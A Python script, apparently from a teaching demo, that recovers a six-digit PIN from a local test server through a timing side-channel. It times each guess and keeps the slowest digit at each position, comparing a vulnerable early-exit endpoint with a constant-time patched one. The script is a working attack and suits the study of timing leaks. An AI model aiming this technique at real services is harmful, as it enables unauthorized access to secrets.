"""
Timing attack script.

Recovers a PIN from patched_server.py ONE CHARACTER AT A TIME by measuring
how long each guess takes to be rejected. /check-vulnerable uses an
early-exit comparison that takes measurably longer for guesses that are
correct further in, so the slowest guess at each position reveals that
position's digit. /check-attack-patched guards an equally-long secret with
a constant-time comparison, so the same procedure should fail against it.

Usage:
    python attack.py --endpoint /check-vulnerable
    python attack.py --endpoint /check-attack-patched
    python attack.py --endpoint /check-vulnerable --csv attack_results.csv
"""

import argparse
import csv
import json
import statistics
import time
import urllib.request
from pathlib import Path

PIN_LENGTH = 6
DIGITS = "0123456789"
SAMPLES_PER_GUESS = 7  # repeat each guess and take the median, to reduce noise


def send_guess(base_url, endpoint, pin):
    body = json.dumps({"pin": pin}).encode("utf-8")
    req = urllib.request.Request(
        base_url + endpoint, data=body,
        headers={"Content-Type": "application/json"}, method="POST",
    )
    start = time.perf_counter()
    with urllib.request.urlopen(req) as resp:
        resp.read()
    return (time.perf_counter() - start) * 1000


def measure_digit(base_url, endpoint, known_prefix, candidate):
    filler = "0" * (PIN_LENGTH - len(known_prefix) - 1)
    guess = known_prefix + candidate + filler
    samples = [send_guess(base_url, endpoint, guess) for _ in range(SAMPLES_PER_GUESS)]
    return statistics.median(samples)


def recover_pin(base_url, endpoint, rows, verbose=True):
    known_prefix = ""
    for position in range(PIN_LENGTH):
        timings = {digit: measure_digit(base_url, endpoint, known_prefix, digit) for digit in DIGITS}
        best_digit = max(timings, key=timings.get)
        for digit, median_ms in timings.items():
            rows.append({
                "endpoint": endpoint, "position": position,
                "digit": digit, "median_ms": f"{median_ms:.4f}",
                "picked": digit == best_digit,
            })
        known_prefix += best_digit
        if verbose:
            ranked = sorted(timings.items(), key=lambda kv: -kv[1])
            top3 = ", ".join(f"{d}={t:.2f}ms" for d, t in ranked[:3])
            print(f"  position {position}: picked '{best_digit}'  (top candidates: {top3})")
    return known_prefix


def confirm(base_url, endpoint, pin):
    body = json.dumps({"pin": pin}).encode("utf-8")
    req = urllib.request.Request(
        base_url + endpoint, data=body,
        headers={"Content-Type": "application/json"}, method="POST",
    )
    with urllib.request.urlopen(req) as resp:
        return json.loads(resp.read())["accepted"]


def main():
    parser = argparse.ArgumentParser(description="Timing attack against a PIN check endpoint.")
    parser.add_argument("--url", default="http://127.0.0.1:8000")
    parser.add_argument("--endpoint", default="/check-vulnerable",
                         choices=["/check-vulnerable", "/check-attack-patched"])
    parser.add_argument("--csv", default=None, help="append per-digit timings to this CSV file")
    args = parser.parse_args()

    print(f"Attacking {args.url}{args.endpoint} ...")
    rows = []
    start = time.perf_counter()
    recovered = recover_pin(args.url, args.endpoint, rows)
    elapsed = time.perf_counter() - start
    accepted = confirm(args.url, args.endpoint, recovered)

    print()
    print(f"Recovered PIN: {recovered}")
    print(f"Server accepted it: {accepted}")
    print(f"Total requests sent: {PIN_LENGTH * len(DIGITS) * SAMPLES_PER_GUESS}")
    print(f"Total time: {elapsed:.2f}s")

    if args.csv:
        write_header = not Path(args.csv).exists()
        with open(args.csv, "a", newline="", encoding="utf-8") as file:
            writer = csv.DictWriter(file, fieldnames=["endpoint", "position", "digit", "median_ms", "picked"])
            if write_header:
                writer.writeheader()
            writer.writerows(rows)
        print(f"Wrote {len(rows)} rows to {args.csv}")


if __name__ == "__main__":
    main()
